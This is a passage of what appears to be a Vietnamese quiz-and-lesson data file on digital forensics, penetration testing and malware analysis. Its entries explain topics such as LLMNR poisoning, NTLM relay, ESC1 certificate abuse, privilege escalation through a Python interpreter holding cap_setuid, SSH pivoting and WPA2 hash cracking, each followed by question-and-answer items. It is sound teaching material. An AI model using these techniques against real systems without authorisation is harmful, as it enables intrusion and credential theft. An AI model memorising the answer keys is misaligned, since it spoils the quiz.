     "Với điều tra, đây là cách tìm dấu của file đã bị xoá: file mất rồi, nhưng bản ghi tạo, đổi tên và xoá nó có thể vẫn còn trong journal. Kẻ tấn công đổi tên công cụ cho giống file hệ thống cũng để lại bản ghi đổi tên.\n\n"
     "Trên máy đang chạy, Windows có sẵn lệnh `fsutil usn`. `fsutil usn queryjournal c:` cho biết thông tin và dung lượng journal, còn `fsutil usn readjournal` đọc các bản ghi. Journal có dung lượng giới hạn nên bản ghi cũ bị đè dần, cần thu sớm.",
     [("Lệnh fsutil usn nào đọc các bản ghi trong journal?", ["readjournal", "fsutil usn readjournal"],
       "readjournal liệt kê bản ghi USN. Trong ảnh đĩa thì dùng công cụ như MFTECmd để đọc journal."),
      ("Lệnh fsutil usn nào xem thông tin và dung lượng của journal?", ["queryjournal", "fsutil usn queryjournal"],
       "queryjournal cho biết journal đang chiếm bao nhiêu và còn giữ tới đâu, giúp đoán khoảng thời gian còn dấu vết.")]),

    ("dfir", "Thùng rác Windows: file $I kể lại chuyện đã xoá",
     "Khi xoá một file vào thùng rác trên Windows Vista trở về sau, nó không biến mất mà được chuyển vào thư mục `$Recycle.Bin` ở gốc ổ đĩa. Mỗi người dùng có một thư mục con đặt tên theo SID của họ, nên biết ngay ai đã xoá.\n\n"
     "Mỗi file bị xoá sinh ra một cặp. File bắt đầu bằng `$R` là chính nội dung file, chỉ bị đổi tên. File bắt đầu bằng `$I` là siêu dữ liệu: đường dẫn và tên gốc, kích thước, và thời điểm xoá.\n\n"
     "Ngay cả khi người dùng đã dọn thùng rác, phân tích ổ đĩa vẫn có thể tìm lại các file $I còn sót, và chỉ một file $I nhỏ cũng đủ chứng minh một file tên `bao_cao_mat.xlsx` từng tồn tại và bị xoá lúc nào.",
     [("File nào trong thùng rác chứa đường dẫn gốc và thời điểm xoá?", ["$I"],
       "$I chứa siêu dữ liệu, $R chứa nội dung. Hai file cùng phần đuôi tên là một cặp."),
      ("Thư mục con trong $Recycle.Bin được đặt tên theo gì của người dùng?", ["SID"],
       "SID gắn việc xoá với một tài khoản cụ thể, kể cả khi tên tài khoản đã bị đổi.")]),

    ("dfir", "SRUM: Windows tự đếm tài nguyên từng ứng dụng dùng",
     "System Resource Usage Monitor (SRUM) là tính năng Windows dùng để thống kê tài nguyên. Dữ liệu của nó nằm trong file `SRUDB.dat` ở `\\Windows\\System32\\sru\\`, theo định dạng cơ sở dữ liệu ESE (Extensible Storage Engine).\n\n"
     "SRUM ghi tên và đường dẫn ứng dụng đã chạy, SID người chạy, số byte ứng dụng đọc và ghi xuống ổ đĩa, các mạng máy đã kết nối, và mức dùng mạng theo ứng dụng. Nó còn ghi thời gian CPU và mức dùng pin.\n\n"
     "Giá trị lớn với điều tra rò rỉ dữ liệu: một công cụ như `nc.exe` đẩy đi lượng dữ liệu lớn vẫn có thể hiện trong SRUM, kể cả khi file đã bị xoá. Công cụ srum-dump giúp đọc file này thành bảng.",
     [("File cơ sở dữ liệu của SRUM tên là gì?", ["SRUDB.dat", "SRUDB"],
       "SRUDB.dat nằm trong System32\\sru. Thu file này cùng hive SOFTWARE để giải nghĩa đầy đủ."),
      ("SRUDB.dat dùng định dạng cơ sở dữ liệu nào?", ["ESE", "Extensible Storage Engine"],
       "ESE là định dạng Microsoft dùng cho nhiều cơ sở dữ liệu nội bộ. Cần công cụ hiểu ESE mới đọc được.")]),

    ("dfir", "Lịch sử Chrome và mốc thời gian năm 1601",
     "Chrome lưu lịch sử duyệt web trong một file tên `History`, nằm trong thư mục hồ sơ của trình duyệt. File này là cơ sở dữ liệu SQLite, nên mở được bằng bất kỳ công cụ SQLite nào.\n\n"
     "Bảng `visits` có cột `visit_time`, nhưng con số trong đó trông rất lạ. Nó là số micro giây tính từ ngày 1 tháng 1 năm 1601 theo giờ UTC. Muốn đổi ra ngày giờ, cộng số micro giây đó vào mốc 1601-01-01.\n\n"
     "Đừng nhầm với FILETIME của Windows: FILETIME cũng tính từ năm 1601 nhưng đếm theo đơn vị 100 nano giây. Dùng nhầm công thức là lệch cả dòng thời gian. Công cụ như Hindsight đọc sẵn và đổi giờ hộ bạn.",
     [("File History của Chrome là cơ sở dữ liệu loại gì?", ["SQLite"],
       "Là SQLite nên bạn truy vấn thẳng bằng SQL, ví dụ nối bảng visits với urls để có địa chỉ đầy đủ."),
      ("Mốc thời gian của Chrome tính từ năm nào?", ["1601"],
       "Micro giây kể từ 1601-01-01 UTC. FILETIME cùng mốc nhưng đơn vị 100 nano giây.")]),

    ("dfir", "Mã độc Linux tự xoá mình? Hỏi /proc",
     "Trên Linux, kẻ tấn công hay chạy một file rồi xoá ngay để không để lại gì trên ổ đĩa. Nhưng chừng nào tiến trình còn chạy, hệ điều hành vẫn giữ file đó.\n\n"
     "Mỗi tiến trình có thư mục `/proc/PID/`, trong đó `exe` là một liên kết tới file thực thi. Nếu file gốc đã bị xoá, nội dung liên kết có thêm chữ ` (deleted)` ở cuối đường dẫn. Lệnh `ls -l /proc/*/exe 2>/dev/null | grep deleted` là cách săn nhanh.\n\n"
     "Điều quý nhất: mở liên kết này vẫn mở được chính file thực thi. Vì vậy `cp /proc/1234/exe /tmp/mau.bin` lấy lại được bản sao để phân tích. Đừng giết tiến trình trước khi làm việc này, giết xong là mất mẫu.",
     [("Liên kết của tiến trình chạy từ file đã xoá có thêm chữ gì?", ["(deleted)", "deleted"],
       "Chuỗi ' (deleted)' được nối vào đường dẫn gốc. Tiến trình hợp lệ hiếm khi chạy từ file đã xoá."),
      ("Trong /proc/PID/, liên kết nào trỏ tới file thực thi của tiến trình?", ["exe", "/proc/PID/exe"],
       "Đọc liên kết exe là mở được chính file thực thi, nên chép nó ra là thu được mẫu mã độc.")]),

    ("dfir", "Volatility: tìm tiến trình đã trốn và mã bị tiêm",
     "Volatility 3 có nhiều cách liệt kê tiến trình trong bản dump RAM Windows. `windows.pslist` đi theo danh sách tiến trình mà hệ điều hành đang giữ. Rootkit có thể gỡ tiến trình khỏi danh sách đó để ẩn mình.\n\n"
     "`windows.psscan` làm khác: quét toàn bộ bộ nhớ tìm cấu trúc tiến trình. Nó thấy được tiến trình đã bị gỡ khỏi danh sách và cả tiến trình đã kết thúc mà dấu vết còn sót. So kết quả psscan với pslist, cái nào chỉ có ở psscan là đáng xem.\n\n"
     "Với mã bị tiêm, `malfind` liệt kê các vùng nhớ của tiến trình có thể chứa mã tiêm vào, thường là vùng vừa ghi được vừa chạy được mà không ứng với file nào. Ở bản mới, plugin này chuyển sang `windows.malware.malfind`.",
     [("Plugin Volatility nào quét bộ nhớ để tìm cả tiến trình bị ẩn?", ["psscan", "windows.psscan"],
       "psscan không tin vào danh sách của hệ điều hành mà quét tìm cấu trúc tiến trình, nên bắt được trò gỡ khỏi danh sách."),
      ("Plugin Volatility nào liệt kê vùng nhớ có thể chứa mã bị tiêm?", ["malfind", "windows.malfind", "windows.malware.malfind"],
       "malfind là bước đầu kinh điển khi nghi tiêm mã. Kết quả có thể báo nhầm, nên cần xem nội dung vùng nhớ.")]),

    ("dfir", "KAPE: thu nhanh, xử lý ngay",
     "Khi phải điều tra nhiều máy, chép nguyên ổ đĩa mỗi máy là quá chậm. KAPE (Kroll Artifact Parser and Extractor) của Eric Zimmerman là công cụ triage: tìm đúng các dấu vết cần thiết, thu về và phân tích.\n\n"
     "KAPE chia việc làm hai phần. Targets định nghĩa cần thu gì, ví dụ RegistryHives, các file log sự kiện, hay bộ thu cơ bản BasicCollection. Modules định nghĩa chạy công cụ nào trên dữ liệu đã thu, ví dụ RegRipper, PECmd cho Prefetch, EvtxECmd cho log sự kiện. File chạy của các module đặt trong thư mục `Modules\\bin`.\n\n"
     "Nhờ vậy, chỉ trong vài phút bạn có cả bản sao dấu vết lẫn bảng kết quả dạng CSV để đưa vào dòng thời gian.",
     [("Trong KAPE, phần định nghĩa cần thu những dấu vết nào gọi là gì?", ["Targets", "Target"],
       "Targets chọn file cần lấy. Có thể gộp nhiều target thành một bộ để dùng lại."),
      ("Phần định nghĩa chạy công cụ nào trên dữ liệu đã thu gọi là gì?", ["Modules", "Module"],
       "Modules biến dữ liệu thô thành kết quả đọc được, ví dụ CSV từ log sự kiện qua EvtxECmd.")]),

    ("dfir", "Dấu vết RDP trên máy bị kết nối tới",
     "Khi điều tra di chuyển ngang qua Remote Desktop, ngoài 4624 kiểu đăng nhập 10 trong log Security, còn các log riêng của Terminal Services.\n\n"
     "Trong log `Microsoft-Windows-TerminalServices-RemoteConnectionManager/Operational`, Event ID 1149 có dòng mô tả là xác thực người dùng thành công, kèm tên tài khoản và địa chỉ nguồn. Đừng tin hẳn dòng mô tả: nếu máy tắt NLA (xác thực trước khi mở phiên), 1149 có thể xuất hiện khi người kia mới tới màn hình đăng nhập. Phải ghép với 4624 và các sự kiện phiên mới biết họ có thật sự vào máy.\n\n"
     "Trong log `Microsoft-Windows-TerminalServices-LocalSessionManager/Operational`, Event ID 24 là phiên bị ngắt kết nối, 25 là kết nối lại phiên thành công. Một phiên bị ngắt rồi kết nối lại lúc nửa đêm từ địa chỉ lạ là chuỗi đáng dựng lại thành dòng thời gian.",
     [("Event ID nào trong log RemoteConnectionManager ghi tên tài khoản và địa chỉ nguồn của một kết nối RDP?", ["1149"],
       "1149 nằm trong log Operational của RemoteConnectionManager. Nó cho biết ai kết nối tới từ đâu, còn đăng nhập được hay không thì xem 4624."),
      ("Trong log LocalSessionManager, Event ID nào là kết nối lại phiên thành công?", ["25"],
       "24 là ngắt kết nối, 25 là kết nối lại. Cặp này cho biết ai quay lại một phiên đang treo.")]),

    ("pentest", "Certificate Transparency: tìm tên miền con mà không gửi gói nào",
     "Mỗi khi một chứng chỉ TLS được cấp, nó thường được ghi vào các nhật ký công khai theo cơ chế Certificate Transparency, mô tả trong RFC 6962. Nhật ký là một cây Merkle chỉ được ghi thêm, không sửa được, để ai cũng kiểm tra được các nhà cấp chứng chỉ.\n\n"
     "Với pentester, đây là mỏ vàng do thám thụ động. Chứng chỉ ghi tên miền nó bảo vệ, nên tìm theo tên miền mục tiêu trên các trang tra cứu như crt.sh là ra hàng loạt tên miền con: `vpn.`, `dev.`, `staging.`, kể cả những máy chủ quên gỡ.\n\n"
     "Vì bạn chỉ đọc nhật ký công khai, mục tiêu không thấy bất kỳ kết nối nào từ bạn. Nhưng nhớ kiểm tra phạm vi được phép trước khi chạm vào các tên miền tìm được.",
     [("Cơ chế ghi công khai mọi chứng chỉ TLS được cấp gọi là gì?", ["Certificate Transparency", "CT"],
       "Certificate Transparency giúp phát hiện chứng chỉ cấp sai, và vô tình trở thành nguồn liệt kê tên miền con rất tốt."),
      ("RFC nào mô tả Certificate Transparency?", ["6962", "RFC 6962"],
       "RFC 6962 định nghĩa nhật ký là cây Merkle chỉ ghi thêm, nên có thể chứng minh bản mới chứa trọn bản cũ.")]),

    ("pentest", "ffuf: dò thư mục ẩn và lọc bớt nhiễu",
     "ffuf là công cụ fuzz web viết bằng Go. Cách dùng cơ bản: đặt từ khoá `FUZZ` vào chỗ muốn thay, ví dụ `ffuf -w wordlist.txt -u https://target/FUZZ`. Mỗi dòng trong wordlist sẽ được thử vào vị trí đó.\n\n"
     "Mặc định ffuf chỉ hiện phản hồi có mã trạng thái nằm trong 200-299, 301, 302, 307, 401, 403, 405 và 500, điều chỉnh bằng `-mc`. Vấn đề hay gặp là trang trả 200 cho mọi đường dẫn, kể cả không tồn tại, khiến kết quả ngập rác.\n\n"
     "Khi đó dùng bộ lọc: `-fs` lọc theo kích thước phản hồi, `-fc` lọc theo mã trạng thái. Chạy thử vài đường dẫn vô nghĩa, ghi lại kích thước trang lỗi rồi lọc nó đi, phần còn lại mới là thứ đáng xem.",
     [("Từ khoá nào đánh dấu vị trí ffuf thay giá trị từ wordlist?", ["FUZZ"],
       "FUZZ đặt được ở URL, header hay thân request. Dùng nhiều wordlist thì đặt tên từ khoá riêng cho từng cái."),
      ("Tham số ffuf nào lọc bỏ kết quả theo kích thước phản hồi?", ["-fs"],
       "-fs bỏ các phản hồi có kích thước chỉ định, cách nhanh nhất để gạt trang lỗi giả dạng 200.")]),

    ("pentest", "nmap: từ cổng mở tới phiên bản dịch vụ",
     "Biết cổng mở mới là bước đầu. Để khai thác, bạn cần biết dịch vụ gì và phiên bản nào. Tham số `-sV` bật nhận diện phiên bản: nmap gửi thêm thăm dò và so phản hồi với cơ sở dữ liệu của nó.\n\n"
     "`-sC` chạy bộ script mặc định của Nmap Scripting Engine, tương đương `--script=default`, lấy thêm thông tin như tiêu đề trang web hay chứng chỉ. `-A` gộp nhận diện hệ điều hành, nhận diện phiên bản, script và traceroute.\n\n"
     "Mặc định nmap chỉ quét khoảng một nghìn cổng phổ biến. Dịch vụ quản trị hay chạy ở cổng lạ, nên với mục tiêu quan trọng hãy dùng `-p-` để quét đủ từ cổng 1 tới 65535.",
     [("Tham số nmap nào bật nhận diện phiên bản dịch vụ?", ["-sV"],
       "-sV cho ra dòng như 'OpenSSH 8.2p1', đủ để tra lỗ hổng theo phiên bản."),
      ("Tham số nmap nào quét toàn bộ cổng từ 1 tới 65535?", ["-p-"],
       "-p- là viết tắt cho dải 1-65535. Quét lâu hơn nhưng không bỏ sót dịch vụ ở cổng lạ.")]),

    ("pentest", "LLMNR poisoning: trả lời hộ câu hỏi không ai trả lời",
     "Khi máy Windows không phân giải được một tên qua DNS, ví dụ do người dùng gõ sai tên share, nó có thể hỏi cả mạng LAN bằng LLMNR (Link-Local Multicast Name Resolution, RFC 4795). LLMNR dùng cổng 5355, câu hỏi IPv4 gửi tới địa chỉ multicast 224.0.0.252.\n\n"
     "Ai trong mạng cũng nghe được và trả lời được. Công cụ như Responder nhận bừa là chính máy đó, nạn nhân liền gửi xác thực tới, và kẻ tấn công thu được hash NetNTLMv2. Mang về bẻ offline bằng hashcat chế độ 5600.\n\n"
     "Cách phòng: tắt LLMNR và NBT-NS bằng Group Policy nếu không cần, đặt mật khẩu dài để hash bị bắt cũng khó bẻ, và theo dõi máy nào trả lời truy vấn LLMNR liên tục.",
     [("LLMNR dùng cổng số mấy?", ["5355"],
       "5355 cho cả UDP và TCP. Lưu lượng UDP 5355 tới 224.0.0.252 là truy vấn LLMNR."),
      ("Hashcat dùng chế độ số mấy để bẻ NetNTLMv2?", ["5600"],
       "5600 là NetNTLMv2, còn 5500 là NetNTLMv1. Đừng nhầm với 1000 là hash NTLM lấy từ SAM hay NTDS.")]),

    ("pentest", "NTLM relay: không bẻ hash, chuyển tiếp luôn",
     "Bắt được một lần xác thực NTLM, bạn không nhất thiết phải bẻ nó. NTLM relay chuyển tiếp chính lần xác thực đó tới một máy khác, và được đăng nhập ở đó với quyền của nạn nhân. Công cụ quen thuộc là `ntlmrelayx` trong bộ Impacket.\n\n"
     "Cách chặn chính với SMB là bắt buộc ký gói tin (SMB signing): chữ ký gắn với nội dung và danh tính hai bên, nên gói bị chuyển tiếp không dùng được. ntlmrelayx sẽ báo không relay được tới máy yêu cầu ký. Với dịch vụ HTTP, Extended Protection for Authentication (EPA) đóng vai tương tự.\n\n"
     "Windows 11 bản 24H2 Enterprise, Pro và Education bắt buộc ký SMB cả chiều đi lẫn chiều đến theo mặc định, còn Windows Server 2025 chỉ bắt buộc chiều đi. Máy cũ hơn thường cần bật bằng chính sách.",
     [("Tính năng nào của SMB chặn được tấn công NTLM relay?", ["SMB signing", "signing", "ký SMB", "ký gói SMB"],
       "Khi máy đích bắt buộc ký, gói xác thực bị chuyển tiếp không có chữ ký hợp lệ nên bị từ chối."),
      ("Công cụ nào trong Impacket dùng để relay xác thực NTLM?", ["ntlmrelayx", "ntlmrelayx.py"],
       "ntlmrelayx nhận xác thực từ nạn nhân rồi chuyển tới đích, thường đi cùng một công cụ đầu độc tên như Responder.")]),

    ("pentest", "BloodHound: vẽ đường đi tới Domain Admins",
     "Trong Active Directory lớn, đường tới quyền cao nhất thường không thẳng: người dùng A có quyền quản trị trên máy B, trên máy B đang có phiên của C, mà C lại thuộc một nhóm đặc quyền. BloodHound biến những quan hệ đó thành đồ thị để tìm đường ngắn nhất.\n\n"
     "Dữ liệu được thu bằng SharpHound, bộ thu chính thức viết bằng C#. Từ domain controller nó lấy thành viên nhóm, quan hệ tin cậy, quyền trên đối tượng AD, liên kết Group Policy và cây OU. Từ các máy trong miền nó lấy thành viên nhóm quản trị cục bộ, nhóm Remote Desktop và các phiên đăng nhập.\n\n"
     "Kết quả là nhiều file JSON gói trong một file zip, nạp vào giao diện BloodHound. Đội phòng thủ dùng chính công cụ này để cắt bớt đường trước khi kẻ tấn công tìm ra.",
     [("Bộ thu dữ liệu chính thức của BloodHound tên là gì?", ["SharpHound"],
       "SharpHound thu từ cả domain controller lẫn từng máy, nên đường đi qua phiên đăng nhập cũng hiện ra."),
      ("SharpHound xuất dữ liệu thành các file định dạng gì trước khi nén zip?", ["JSON"],
       "Nhiều file JSON được gói vào một zip để nạp vào BloodHound một lần.")]),

    ("pentest", "ESC1: xin chứng chỉ đứng tên người khác",
     "Active Directory Certificate Services cấp chứng chỉ theo các mẫu (template). Bài nghiên cứu Certified Pre-Owned của SpecterOps đặt tên các kiểu cấu hình sai là ESC1, ESC2, và tiếp tục.\n\n"
     "ESC1 xảy ra khi một mẫu hội đủ: người dùng thường được quyền xin, không cần quản lý duyệt, có EKU dùng để xác thực như Client Authentication, và bật cờ ENROLLEE_SUPPLIES_SUBJECT cho người xin tự điền thông tin chủ thể.\n\n"
     "Khi đó, kẻ tấn công xin một chứng chỉ ghi tên thay thế là `Administrator`, rồi dùng nó xin vé TGT qua PKINIT, ví dụ bằng Rubeus. Kết quả là mạo danh trọn vẹn tài khoản đó. Cách sửa: tắt cờ tự điền chủ thể hoặc bật bước duyệt, và thu hẹp ai được quyền xin.",
     [("Kiểu cấu hình sai cho người xin tự điền chủ thể có tên gọi là gì?", ["ESC1"],
       "ESC1 là kiểu đầu tiên trong Certified Pre-Owned, cũng là kiểu hay gặp nhất khi kiểm thử AD CS."),
      ("EKU phổ biến nào khiến chứng chỉ dùng được để đăng nhập?", ["Client Authentication"],
       "Ngoài Client Authentication, các EKU như PKINIT Client Authentication, Smart Card Logon hay Any Purpose cũng thoả điều kiện.")]),

    ("pentest", "Linux capabilities: quyền root chia nhỏ, và bị lạm dụng",
     "Linux chia quyền của root thành nhiều mảnh gọi là capabilities. Thay vì gắn SUID cho cả file, quản trị viên có thể chỉ cấp một mảnh, ví dụ cho một chương trình quyền mở cổng thấp. Capabilities gắn vào file được đặt bằng `setcap` và xem bằng `getcap`.\n\n"
     "Mảnh nguy hiểm nhất là `CAP_SETUID`: nó cho phép đổi UID của tiến trình tuỳ ý. Nếu một trình thông dịch như Python được gắn `cap_setuid`, người dùng thường chỉ cần gọi `os.setuid(0)` rồi mở shell là thành root.\n\n"
     "Khi leo quyền trên Linux, ngoài tìm file SUID, hãy chạy `getcap` đệ quy trên toàn hệ thống. Với người phòng thủ, mọi capability gắn vào trình thông dịch hay trình soạn thảo đều nên bị gỡ.",
     [("Lệnh nào xem capabilities gắn trên file?", ["getcap"],
       "getcap đi cùng setcap trong gói libcap. Kết quả dạng '/usr/bin/python3 cap_setuid=ep' là lỗ hổng rõ ràng."),
      ("Capability nào cho phép đổi UID của tiến trình tuỳ ý?", ["CAP_SETUID"],
       "CAP_SETUID cho gọi setuid với UID bất kỳ, kể cả 0. Gắn nó cho trình thông dịch là trao luôn quyền root.")]),

    ("pentest", "SeImpersonatePrivilege: từ tài khoản dịch vụ lên SYSTEM",
     "Chiếm được một web shell trên IIS hay MSSQL, bạn thường chỉ là một tài khoản dịch vụ. Nhưng tài khoản dịch vụ hay có một đặc quyền rất đáng giá: `SeImpersonatePrivilege`, tên hiển thị là Impersonate a client after authentication.\n\n"
     "Theo mặc định, quyền này thuộc Administrators, Local Service, Network Service và Service. Microsoft cảnh báo: ai có nó có thể dựng một dịch vụ, lừa một client có quyền cao kết nối tới qua RPC hay named pipe, rồi mạo danh client đó để nâng quyền lên mức hệ thống.\n\n"
     "Đó là nguyên lý của cả họ công cụ 'Potato' và các biến thể. Vì vậy việc đầu tiên sau khi có shell trên Windows là xem phiên hiện tại có đặc quyền nào.",
     [("Tên hằng của đặc quyền Impersonate a client after authentication là gì?", ["SeImpersonatePrivilege"],
       "Thấy SeImpersonatePrivilege ở trạng thái có trong phiên của bạn là có đường thử lên SYSTEM."),
      ("Kể một tài khoản dịch vụ mặc định được cấp quyền này.", ["Network Service", "Local Service", "Service"],
       "Mặc định gồm Administrators, Local Service, Network Service và Service, nên dịch vụ web hay cơ sở dữ liệu thường có sẵn.")]),

    ("pentest", "SSH tunnel: đi xuyên qua máy đã chiếm",
     "Khi chiếm được một máy có SSH nằm giữa hai mạng, bạn có thể dùng nó làm bàn đạp vào mạng bên trong. OpenSSH có sẵn hai kiểu chuyển cổng hay dùng.\n\n"
     "`-L` là chuyển cổng cục bộ: kết nối tới một cổng trên máy bạn được chuyển tới một máy và cổng cụ thể phía bên kia. Ví dụ `ssh -L 8080:10.0.0.5:80 user@pivot` để mở web nội bộ ở `localhost:8080`.\n\n"
     "`-D` là chuyển cổng động: ssh tự đóng vai máy chủ SOCKS4 hoặc SOCKS5 trên máy bạn. Ví dụ `ssh -D 1080 user@pivot`, rồi cho công cụ của bạn đi qua proxy SOCKS đó là với tới mọi máy mà máy bàn đạp thấy, không cần mở từng cổng một.",
     [("Tham số ssh nào biến kết nối thành proxy SOCKS động?", ["-D"],
       "-D hỗ trợ SOCKS4 và SOCKS5. Kết hợp proxychains là đưa được hầu hết công cụ qua tunnel."),
      ("Tham số ssh nào chuyển một cổng cục bộ tới một máy và cổng cụ thể?", ["-L"],
       "-L chỉ chuyển một đích cố định, hợp khi bạn chỉ cần một dịch vụ. Cần nhiều đích thì dùng -D.")]),

    ("pentest", "CVSS 3.1: con số nào là nghiêm trọng",
     "Báo cáo pentest gần như luôn chấm điểm lỗ hổng theo CVSS, do FIRST duy trì. Điểm cơ sở từ 0 tới 10 được đổi sang mức chữ để người đọc nắm nhanh.\n\n"
     "Theo thang của CVSS v3.1: 0.0 là None, 0.1 tới 3.9 là Low, 4.0 tới 6.9 là Medium, 7.0 tới 8.9 là High, và 9.0 tới 10.0 là Critical.\n\n"
     "Điểm CVSS đo mức nghiêm trọng kỹ thuật, không phải rủi ro thực tế với tổ chức. Một lỗi 9.8 trên máy không nối mạng có thể ít khẩn cấp hơn một lỗi 6.5 trên cổng thanh toán. Báo cáo tốt ghi cả chuỗi vector, để người đọc thấy vì sao ra con số đó.",
     [("Theo CVSS v3.1, mức Critical bắt đầu từ điểm bao nhiêu?", ["9.0", "9", "9,0"],
       "Critical là 9.0 tới 10.0. Chuỗi vector đi kèm cho biết điểm đến từ yếu tố nào."),
      ("Một lỗ hổng 7.5 điểm thuộc mức nào?", ["High", "cao"],
       "High là 7.0 tới 8.9. Dưới 7.0 là Medium.")]),

    ("pentest", "Burp Suite: Repeater để thử tay, Intruder để thử hàng loạt",
     "Burp Suite là bộ công cụ chặn và sửa request giữa trình duyệt và ứng dụng web. Hai công cụ dùng nhiều nhất khi kiểm thử là Repeater và Intruder.\n\n"
     "Repeater cho bạn sửa một request HTTP hoặc WebSocket rồi gửi đi lại nhiều lần, xem phản hồi thay đổi ra sao. Đây là nơi thử thủ công: đổi một tham số, thêm dấu nháy, đổi id người dùng, và quan sát.\n\n"
     "Intruder dùng để tự động hoá các cuộc tấn công tuỳ chỉnh: bạn đánh dấu các vị trí trong request, chọn danh sách payload, và Intruder lần lượt chèn vào. Nó hợp để dò tham số, thử danh sách giá trị hay đếm id. Quy trình quen thuộc là tìm điểm lạ bằng Repeater, rồi mở rộng bằng Intruder.",
     [("Công cụ Burp nào để sửa và gửi lại một request nhiều lần?", ["Repeater"],
       "Repeater giữ lịch sử từng lần gửi, tiện so phản hồi trước và sau khi sửa."),
      ("Công cụ Burp nào tự động chèn payload vào các vị trí đánh dấu?", ["Intruder"],
       "Intruder chạy tấn công tuỳ chỉnh hàng loạt. Bản Community bị giới hạn tốc độ.")]),

    ("pentest", "Bẻ Wi-Fi WPA2 với hashcat 22000",
     "Muốn kiểm tra mật khẩu Wi-Fi WPA2-Personal, pentester bắt dữ liệu xác thực rồi bẻ offline. Có hai nguồn: các khung EAPOL trao đổi khi một thiết bị kết nối vào mạng, và PMKID mà điểm truy cập có thể gửi ra mà không cần chờ ai kết nối.\n\n"
     "Hashcat gom cả hai vào một chế độ là 22000, tên WPA-PBKDF2-PMKID+EAPOL. PMKID và EAPOL có thể nằm chung một file. Các định dạng cũ `.cap` và `.hccapx` không còn được hỗ trợ trực tiếp: file `.cap` phải chuyển đổi trước bằng công cụ như hcxpcapngtool.\n\n"
     "Với người phòng thủ, bài học là mật khẩu Wi-Fi phải dài và ngẫu nhiên, vì kẻ tấn công thử offline thoải mái mà điểm truy cập không hay biết.",
     [("Hashcat dùng chế độ số mấy cho WPA (PMKID và EAPOL)?", ["22000"],
       "22000 thay các chế độ cũ tách riêng cho handshake và PMKID, nên một file gộp được cả hai."),
      ("Giá trị nào điểm truy cập gửi ra mà không cần chờ thiết bị khác kết nối?", ["PMKID"],
       "Bắt PMKID không cần đợi người dùng thật kết nối, nên nhanh và kín đáo hơn bắt handshake.")]),

    ("malware", "Bên trong file PE: từ MZ tới PE",
     "File thực thi Windows (.exe, .dll) theo định dạng PE. Đầu file luôn là một đoạn MS-DOS stub, chính là chỗ có chữ MZ quen thuộc. Đoạn này chỉ để in ra câu báo chương trình không chạy được trong DOS.\n\n"
     "Chìa khoá nằm ở vị trí 0x3c của stub: tại đó ghi offset tới chữ ký PE. Windows đọc offset này, nhảy tới, và phải thấy 4 byte `PE\\0\\0`, tức hai chữ P và E rồi hai byte 0. Sau chữ ký là các header mô tả máy đích, các section, và bảng nhập IAT.\n\n"
     "Khi phân tích file lạ, bước đầu là đọc giá trị ở 0x3c và kiểm tra chữ ký. Mã độc làm hỏng header hoặc nhét dữ liệu vào khoảng giữa stub và chữ ký là dấu hiệu nên xem kỹ.",
     [("Offset tới chữ ký PE được ghi ở vị trí nào trong MS-DOS stub?", ["0x3c", "3c", "60"],
       "0x3c bằng 60 trong hệ thập phân. Trường này hay được gọi là e_lfanew."),
      ("Tại offset đó, Windows phải thấy hai chữ cái nào, theo sau là hai byte 0?", ["PE"],
       "Chữ ký đầy đủ là 'PE\\0\\0'. Thiếu nó, Windows không coi file là ảnh PE hợp lệ.")]),

    ("malware", "UPX: file nén đánh lừa phân tích tĩnh",
     "Mã độc hay được đóng gói (pack) để che phần ruột: chuỗi ký tự và danh sách hàm gọi bị nén lại, công cụ quét tĩnh chỉ thấy một lớp vỏ. Packer phổ biến nhất là UPX, một packer nguồn mở hỗ trợ nhiều định dạng file thực thi.\n\n"
     "Dấu hiệu nhận ra: tên section như `UPX0`, `UPX1`, rất ít hàm được nhập, và ít chuỗi đọc được. Lệnh `upx -l` in kích thước trước và sau khi nén cùng tỉ lệ nén.\n\n"
     "Với file nén bằng UPX nguyên bản, `upx -d` giải nén trả lại file gốc để phân tích. Nhưng kẻ tấn công hay sửa tên section hay vài byte trong header để `upx -d` báo lỗi. Khi đó phải giải nén thủ công, chạy tới điểm vào gốc rồi dump bộ nhớ ra.",
     [("Packer nguồn mở phổ biến nhất mà mã độc hay dùng tên là gì?", ["UPX"],
       "UPX hợp pháp và phổ biến, nên bị nén bằng UPX chưa chắc là độc, nhưng là lý do để giải nén rồi xem tiếp."),
      ("Tham số nào của upx dùng để giải nén?", ["-d"],
       "-d trả lại file gốc nếu file chưa bị sửa. Lỗi khi giải nén thường nghĩa là ai đó đã cố tình làm hỏng header.")]),

    ("malware", "Mã độc biết mình đang bị soi",
     "Nhiều mẫu mã độc kiểm tra xem mình có đang chạy trong máy ảo hay sandbox phân tích không, nếu có thì giả vờ vô hại. ATT&CK gọi là Virtualization/Sandbox Evasion, mã T1497.\n\n"
     "Kỹ thuật này có ba nhánh con. T1497.001 là kiểm tra hệ thống: tìm tên driver, tiến trình hay địa chỉ MAC của phần mềm ảo hoá, đếm số lõi CPU, dung lượng ổ. T1497.002 là kiểm tra hoạt động người dùng: có di chuột không, có tài liệu gần đây không. T1497.003 là kiểm tra theo thời gian: ngủ thật lâu để sandbox hết giờ phân tích, hoặc đo xem lệnh sleep có bị tua nhanh.\n\n"
     "Với người phân tích, báo cáo sandbox sạch không có nghĩa là file sạch. Nếu thấy mẫu gọi các hàm hỏi thông tin phần cứng rồi thoát ngay, hãy chạy lại trên môi trường giống máy thật hơn.",
     [("Mã ATT&CK của Virtualization/Sandbox Evasion là gì?", ["T1497"],
       "T1497 vừa thuộc Stealth (tên mới của Defense Evasion) vừa thuộc Discovery, vì mã độc phải dò môi trường trước khi né."),
      ("Nhánh con kiểm tra theo thời gian có mã gì?", ["T1497.003", "1497.003"],
       "Time Based Checks gồm ngủ lâu và đo thời gian. Sandbox tua nhanh sleep cũng có thể bị phát hiện qua phép đo này.")]),

    ("malware", "Soi macro Office bằng olevba",
     "Tài liệu Office chứa macro VBA vẫn là đường lây nhiễm quen thuộc. olevba, thuộc bộ python-oletools, đọc được file OLE và OpenXML, trích mã VBA ra và đánh dấu chỗ đáng ngờ mà không cần mở Office.\n\n"
     "olevba xếp từ khoá thành nhóm. AutoExec là tên macro tự chạy khi mở file, như `AutoOpen` trong Word hay `Workbook_Open` trong Excel. Suspicious là từ khoá mã độc hay dùng để tác động lên hệ thống như `Shell` hoặc `URLDownloadToFileA`. IOC là các chỉ báo như URL, IP hay tên file thực thi.\n\n"
     "Một tài liệu có cả AutoExec lẫn Suspicious gần như chắc chắn cần phân tích sâu: macro tự chạy rồi gọi lệnh hay tải file. Chạy `olevba file.doc` là có ngay bảng tóm tắt đó.",
     [("Công cụ nào trong oletools trích và phân tích macro VBA?", ["olevba"],
